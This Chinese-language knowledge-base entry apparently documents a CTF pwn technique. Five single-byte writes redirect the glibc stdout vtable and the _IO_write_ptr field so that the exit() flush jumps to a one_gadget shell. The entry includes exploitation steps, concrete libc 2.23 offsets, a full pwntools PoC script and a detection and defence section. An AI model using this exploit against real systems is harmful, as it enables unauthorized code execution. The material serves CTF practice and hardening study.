---
id: ctf-pwn-stdout-vtable-1byte-redirect-onegadget-writeptr-exit-flush
title: 已知 libc 基址 + 5 次任意单字节写劫持 exit 的 stdout 刷新：1 字节把 vtable 指针改到 libc 内另一张跳表，3 字节把该表 __overflow 槽里的 libc 指针改成 one_gadget，1 字节把 _IO_write_ptr 置 0xff 过检查
type: scenario
domain: ctf
path: ctf/pwn
technique: stdout-vtable-1byte-redirect-onegadget-writeptr-exit-flush
tags:
- ctf
- pwn
- io-file
- vtable
- stdout
- exit
- onegadget
- partial-overwrite
- single-byte-write
- fsop
- glibc
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1401
  verified_at: '2026-12-20T01:25:02+08:00'
  notes: 已对照原文说明与 EXP 核对 5 次单字节写的偏移（0xcc230/0x3c5620/0x3c56f8/0x3c44f8/0xf02a4）与顺序；修正 write_ptr 过 check 表述与 time 导入。未复现。
url: /docs/ctf/pwn/ctf-pwn-stdout-vtable-1byte-redirect-onegadget-writeptr-exit-flush/
draft: false
kb_aliases:
- exit 刷新劫持 stdout vtable 单字节
- 5 次单字节写 onegadget exit
- vtable 指针低字节改向 libc 跳表
- 改 __overflow 槽的 libc 指针为 one_gadget
- _IO_write_ptr 0xff 过 flush 检查
- 任意单字节写 FSOP exit
---

## 一句话结论

程序先泄一个 libc 指针（示例 `gift` 值 = `libc_base + 0xcc230`），随后只给 5 次「8 字节地址 + 1 字节值」的任意单字节写。把这 5 个字节这样花：① 向 libc 内一张跳表的 `__overflow` 槽（`libc + 0x3c44e0 + 0x18`）写 one_gadget 运行时地址的低 3 字节——该槽原本就是一个 libc 函数指针，高 5 字节不用动；② 向 `_IO_2_1_stdout_` 的 vtable 指针槽（`libc + 0x3c56f8`）的第 2 个字节写 `(槽址 >> 8) & 0xff`，1 个字节就把 vtable 指针从原跳表改指到那张表（表首 = 槽址 - 0x18，两张表地址只差第 2 字节）；③ 向 `stdout + 0x28`（`_IO_write_ptr`）写 `0xff`，使 `_IO_write_ptr > _IO_write_base` 成立。程序 `exit()` → `_IO_cleanup` → `_IO_flush_all_lockp` 判定 stdout 有“待刷缓冲” → 调 `vtable->__overflow(stdout, EOF)`，落到被改写的槽 → one_gadget，拿 shell。整个过程不需要改 GOT 或返回地址。

## 原理

- **exit 的 stdout 刷新条件**：`exit()` → `__run_exit_handlers` → `_IO_cleanup` → `_IO_flush_all_lockp` 遍历 `_IO_list_all`，对满足 `fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base` 的流调用 `_IO_OVERFLOW(fp, EOF)`，即 `fp->vtable->__overflow(fp, EOF)`。`_IO_FILE` 偏移：`_flags` 0x00、`_IO_write_base` 0x20、`_IO_write_ptr` 0x28、…、vtable 指针在 `_IO_FILE_plus` 的 0xd8。未刷出时 stdout 的 `_IO_write_ptr` 与 `_IO_write_base` 相等（静态初值均为 0），条件不成立；把 `stdout + 0x28` 单字节写成 `0xff` 使 `_IO_write_ptr` 低字节变为 0xff、大于 `_IO_write_base`（原文仅称“修改 stdout+0x28 过 check”），就“过 check”，exit 时走到 `__overflow` 槽。
- **vtable 指针在 `_IO_2_1_stdout_ + 0xd8`**：它位于 libc 数据段，值指向 libc 内的 `_IO_file_jumps` 一类跳表。libc 内还有别的同构跳表（示例表首 `libc + 0x3c44e0`）：由于两个地址的低字节相同（都是 0xe0）、第 2 字节不同，只覆写 vtable 指针的 1 个字节（地址 `+1`）就把它改指到目标表。`__overflow` 是 `IO_jump_t` 的 `+0x18` 槽，于是新的 `vtable->__overflow` = 目标表 + 0x18 处存的指针（示例地址 `libc + 0x3c44f8`）。
- **3 字节写成立的原因**：目标槽里原本存的就是一个 libc 函数指针（例如某张跳表的 overflow 实现）；把它低 3 字节改成 one_gadget 的运行时低 3 字节（示例 `libc_base + 0xf02a4` 的低 24 位），高 5 字节天然与 libc 基址一致，指针就变成 one_gadget。这要求 one_gadget 偏移与槽内原函数偏移的高位一致（同一 libc 内成立）。
- **字节预算正好 5**：3（槽内 one_gadget 低 3 字节）+ 1（vtable 指针第 2 字节）+ 1（`_IO_write_ptr`）= 5，对应程序给的 5 轮单字节写。顺序上先写槽、再改 vtable 指针、最后改 `_IO_write_ptr`，避免 vtable 提前转向后因其它 stdio 调用提前触发。
- **版本与 vtable 校验**：示例偏移（`_IO_2_1_stdout_` = `0x3c5620`，one_gadget = `0xf02a4`）与常见的 2.23 系 libc 一致，该版本没有 `_IO_vtable_check`。2.24+ 引入了 `_IO_vtable_check`（要求 vtable 落在 `__libc_IO_vtables` 段内）且该段常常只读——此时目标表必须仍在合法段且页可写，1 字节改向才成立；否则需换可写跳表/别的路线。所有偏移都必须按题目提供的 libc 重算。
- **one_gadget 约束**：示例 one_gadget 要求在进入时有满足条件的栈槽（如 `[rsp+0x50] == NULL`）；exit 路径下的栈是否满足取决于题目 libc 与调用深度，不满足就换一个 one_gadget 或改打 system 等。

## 触发条件

- 题目以任意形式给出 libc 基址（示例先印 `gift 0x...,`，`libc_base = 泄露 - 0xcc230`）；
- 存在可重复的「任意地址 + 单字节值」写原语（示例为 5 轮：读 8 字节地址、读 1 字节、写到该地址）；
- 程序最终 `return`/调用 `exit()`（会跑 `_IO_cleanup`），而不是 `_exit`/直接 `syscall` 退出；
- 目标 libc 的 stdout vtable 指针与一张含 `__overflow` 槽的跳表只差 1 个字节（低字节一致），且该槽原值是 libc 函数指针；
- 目标 libc 下该槽/该跳表页可写（2.23 系无校验直接可写；2.24+ 需落在 `__libc_IO_vtables` 且可写）；
- 所选 one_gadget 的栈约束在 exit 调用路径上能满足。

## 利用步骤

1. 读程序给的 libc 泄露（示例 `gift` 值）算 `libc_base`；用题给 libc 查 `_IO_2_1_stdout_`、`stdout + 0xd8` 的 vtable 指针槽地址、目标跳表表首（使表首 `+0x18` 与原 vtable 指针仅差第 2 字节）以及 one_gadget 偏移。
2. 第 1~3 次写：向目标槽 `target`（示例 `libc_base + 0x3c44f8`）及其 `+1`、`+2` 写 one_gadget 运行时地址 `one = libc_base + 0xf02a4` 的低 3 字节（`one & 0xff`、`(one>>8)&0xff`、`(one>>16)&0xff`）。
3. 第 4 次写：向 vtable 指针槽的 `+1` 字节（示例 `libc_base + 0x3c56f9`）写 `(target >> 8) & 0xff`（示例 `0x44`），使 vtable 指针变为 `target - 0x18`，`__overflow` 槽指向已改好的 `target`。
4. 第 5 次写：向 `libc_base + 0x3c5620 + 0x28`（`_IO_write_ptr`）写 `0xff`，让 `_IO_write_ptr > _IO_write_base(0)` 成立。
5. 程序走完 5 次写后退出（或主动触发 exit）：`_IO_flush_all_lockp` 对 stdout 调 `_IO_OVERFLOW` → 目标槽的 one_gadget 被调用 → shell（示例脚本最后 `p.interactive()`）。

## PoC

```python
from pwn import *
context(log_level='debug')
# 示例 libc 偏移（2.23 系）仅作占位，实际按题目 libc 重算
p = remote(host, port)          # 或 process('./pwn')
import time
ru, s = p.recvuntil, p.send
sleep = time.sleep

def to_write(addr, val):        # 程序原语：8 字节地址 + 1 字节值
    s(p64(addr)); sleep(0.1); s(p8(val))

ru('gift ')
libc_base = int(ru(','), 16) - 0xcc230          # gift 泄露 libc+0xcc230
one       = libc_base + 0xf02a4                  # one_gadget
io_stdout = libc_base + 0x3c5620                 # _IO_2_1_stdout_
vt_slot   = libc_base + 0x3c56f8                 # stdout+0xd8: vtable 指针槽
target    = libc_base + 0x3c44e0 + 0x18          # 目标跳表 __overflow 槽

to_write(target,   one & 0xff)                    # 3 字节：槽内 libc 指针 -> one_gadget
to_write(target+1, (one >> 8) & 0xff)
to_write(target+2, (one >> 16) & 0xff)
to_write(vt_slot+1, (target >> 8) & 0xff)         # 1 字节：vtable 指针 -> target-0x18
to_write(io_stdout + 0x28, 0xff)                  # 1 字节：_IO_write_ptr = 0xff 过 check
p.interactive()                                    # 程序 exit() -> _IO_cleanup -> one_gadget
```

说明：`to_write` 的两次 `send` 与 0.1s 间隔只是示例脚本写法（让程序分两次 `read` 读到地址和值）；地址与偏移均需按题目 libc 的符号表重新计算，`target` 必须满足「`target - 0x18` 与原 vtable 指针仅差第 2 字节、且 `target` 处原值是 libc 函数指针」。

## 变体与关联

- **同族（exit 清理 + 少量字节写劫持 stdout vtable + onegadget）**：[[binary-pwn-heap-exit-unbuffer-setbuf-vtable-onegadget]] 走 `_IO_unbuffer_all` 的 `__setbuf` 槽（`+0x58`）、2+3 字节、vtable 指向 stdout 自身可写区；本条走 `_IO_flush_all_lockp` 的 `__overflow` 槽（`+0x18`）、1+3 字节、vtable 指向 libc 内既有跳表，并额外用 `_IO_write_ptr` 单字节过 `write_ptr > write_base` 检查。
- **其它 exit 触发面**：`__libc_atexit` 钩子、`_rtld_global` 锁函数指针（如 [[binary-pwn-format-string-exit-hook-rtld-global]]）、`_IO_list_all` 伪造 FILE 的 FSOP（house of orange 系）。
- **泛化**：任何“单字节/少数字节任意写”原语都可套此模板——找一个与 vtable 指针只差 1 字节的合法跳表、把它的函数槽低 3 字节改成 one_gadget、再单字节触发 exit 刷新；改 stdin/stderr 或用 `__finish`/`__sync` 槽同理。
- **边界**：glibc 2.24+ 的 `_IO_vtable_check` 与只读的 `__libc_IO_vtables`；程序用 `_exit`/不调用 `_IO_cleanup`；stdout 已关闭或已无缓冲；one_gadget 栈约束不满足；只能写 4 次以下或目标表与本条不符时需换目标（如 stdout 自身可写区，见 [[binary-pwn-heap-stdout-inplace-vtable-xsputn-save-base-system]]）。

## 检测与防御

- **消除原语**：不要把“按地址写任意字节”的接口暴露给用户；若必须，限制可写地址范围/对齐并要求整字写，避免 1 字节级定向改写。
- **libc 加固**：使用带 `_IO_vtable_check` 的 glibc 并确保 `__libc_IO_vtables` 所在段只读（RELRO/只读映射）；Full RELRO 只保护程序 GOT，对 libc 数据段无效。
- **运行时检测**：退出前检查 `_IO_2_1_stdout_` 的 vtable 指针是否仍等于 `_IO_file_jumps`、`_IO_write_ptr` 是否被改成异常大值、`vtable->__overflow` 槽是否指向预期函数；监控 `exit` 清理阶段之前的异常 `execve`（one_gadget 直接 execve /bin/sh）。
- **题外加固**：one_gadget 依赖栈上空槽，编译期加 canary/栈布局变化可让特定 gadget 失效，但不能替代上述根本修复。
